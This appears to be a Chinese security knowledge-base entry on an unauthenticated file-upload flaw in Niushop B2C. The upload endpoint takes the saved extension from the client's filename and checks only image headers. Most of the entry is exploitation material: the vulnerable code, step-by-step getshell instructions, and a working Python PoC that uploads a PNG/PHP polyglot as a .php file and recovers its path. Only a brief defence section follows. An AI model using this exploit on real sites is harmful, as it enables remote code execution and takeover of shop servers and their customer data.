---
id: web-generic-file-upload-niushop-photoalbumupload-extension-control-image-header-getshell
title: Niushop B2C photoalbumupload 前台未授权任意后缀上传：扩展名取自原文件名 $ext，仅查文件头，图片头拼 PHP 代码 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: niushop-photoalbumupload-extension-from-filename-image-header-getshell
tags:
- php
- thinkphp
- file-upload
- getshell
- extension-control
- cms
- ecommerce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1381
  verified_at: '2026-12-18T22:03:23+08:00'
  notes: 已对照原文及全部 17 张截图核对：Upload.php 第556-568行 $ext 取原文件名后缀、$newfile=md5($file_new_name.$guid).$ext、validationFile 只查文件头、删 Cookie 后 photoalbumupload 仍成功、响应 JSON file_name=upload/goods/20190103/<md5>.php 与 PoC 的 PNG 字节序列/参数（album_id=30、type=1,2,3,4、file_path=upload/goods/）均与原文一致；原文 Version 单商户 2.2 属测试环境版本，未设 affected_versions。
url: /docs/web/generic/file-upload/web-generic-file-upload-niushop-photoalbumupload-extension-control-image-header-getshell/
draft: false
kb_aliases:
- Niushop 前台 Getshell
- niushop photoalbumupload 上传
- wap/upload/photoalbumupload
- Niushop 任意文件上传
- Niushop $ext 后缀可控
---

## 一句话结论

Niushop B2C 的上传接口 `/index.php?s=/wap/upload/photoalbumupload` 删掉 Cookie 后仍能上传（前台未授权）；落盘后缀 `$ext` 直接取自上传原文件名的最后一段（`explode(".", $this->file_name)`），`validationFile()` 又只查文件头不查扩展名——把 filename 改成 `themin.php`、内容做成「最小合法 PNG/JPEG 头 + `<?php ... ?>`」即可落盘为 `upload/goods/<date>/<md5>.php` 并解析执行，响应 JSON 的 `file_name` 字段回显该 md5 路径。

## 原理

- **后缀可控**：`application/admin/controller/Upload.php` 的 photoalbumupload 分支（原文第 556~568 行）：
```php
if (! $this->validationFile()) { return $this->ajaxFileReturn(); }
$guid = time();
$file_name_explode = explode(".", $this->file_name);
$suffix = count($file_name_explode) - 1;
$ext = "." . $file_name_explode[$suffix];      // 后缀直接取自原文件名
$tmp_array = $file_name_explode; unset($tmp_array[$suffix]);
$file_new_name = implode(".", $tmp_array);
$newfile = md5($file_new_name . $guid) . $ext;  // md5(去后缀原名 . time()) + 原后缀
```
  传 `themin.php` 即得 `.php` 后缀（后台逻辑里没有后缀白名单）。
- **校验只看文件头**：把纯 PHP 文件改名成 `.png` 上传不通过（`validationFile()` 检查文件头），反过来 filename 用 `.php`、内容以图片头开头就能过；原文最终用 Photoshop 生成约 64 字节的最小 1x1 图，再 `cat phpinfo.php >> poc.png`（Windows `type phpinfo.php >> poc.png`）追加 PHP。
- **入口未鉴权**：抓「商品发布 → 媒体设置 → 图片上传」的包，删掉 Cookie 里的 PHPSESSID（或整个 Cookie 删光）重放，仍上传成功 → 前台即可 Getshell。
- **请求字段**：`file_upload`（文件）、`album_id=30`、`type=1,2,3,4`、`file_path=upload/goods/`。
- **路径回显**：响应 JSON 带 `"file_name":"upload/goods/20190103/<md5>.php"`；若把图片内容删得太狠导致图片解析失败，会出现「PHP 已写入但路径不返回」，此时 md5 名不可爆，可去读 ThinkPHP 运行时日志（`/runtime/log/YYYYMM/DD.log`）找落盘文件名。

## 触发条件

- 目标为 Niushop B2C（ThinkPHP），`/index.php?s=/wap/upload/photoalbumupload` 可达且不要求登录态。
- 上传校验只查文件头、不限制后缀且后缀取原文件名；上传目录在 Web 根下且 PHP 可解析。

## 利用步骤

1. 登录后台进「商品发布 → 媒体设置 → 图片上传」抓 multipart 上传包（或直接构造）。
2. `file_upload` 的 filename 写成 `themin.php`，内容为 `\x89PNG\r\n\x1a\n` 开头的最小合法 PNG 后追加 `<?php phpinfo(); ?>`。
3. 删掉 Cookie（或仅留 `action=finish`）重放 POST `/index.php?s=/wap/upload/photoalbumupload`。
4. 从响应 JSON 的 `file_name` 读 md5 路径，请求 `http://target/<file_name>` 执行。

## PoC

```python
import requests
s = requests.Session()
png = (b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1f\x15\xc4\x89"
       b"\x00\x00\x00\x0bIDAT\x08\x99c\xf8\x0f\x04\x00\x09\xfb\x03\xfd\xe3U\xf2\x9c"
       b"\x00\x00\x00\x00IEND\xaeB`\x82<?php phpinfo(); ?>")
files = {'file_upload': ('themin.php', png, 'application/octet-stream')}
data = {'file_path': 'upload/goods/', 'album_id': '30', 'type': '1,2,3,4'}
r = s.post('http://target/index.php', params={'s': '/wap/upload/photoalbumupload'},
           data=data, files=files, cookies={'action': 'finish'})
print(r.text)   # {"file_name":"upload/goods/<date>/<md5>.php", ...}
```

## 变体与关联

- 无路径回显时：读 ThinkPHP 运行时日志找 upload 记录，见 [[web-php-framework-thinkphp-runtime-log-web-exposure-app-debug]]；同类「调试页回显上传路径」见 [[web-generic-file-upload-thinkphp-debug-error-path-leak]]。
- 同类 CMS「扩展名由客户端/原名可控」上传：[[web-generic-file-upload-lkt-uploadimg-type-strreplace-php-webshell]]、[[web-php-rce-wcms-article-upload-extension-control-rce]]。
- 也可用 `GIF89a` 头替代 PNG（原文实测纯 PHP 改名 png 会被文件头检查拒）。

## 检测与防御

- 上传接口统一鉴权；落盘后缀用服务端白名单，不取原文件名。
- 用 getimagesize/finfo 等复合校验并重编码图片；上传目录禁止 PHP 解析。
- 检测：upload/goods 等上传目录下出现 .php 文件/被访问；生产环境关闭 app_debug，避免 runtime 日志被读。
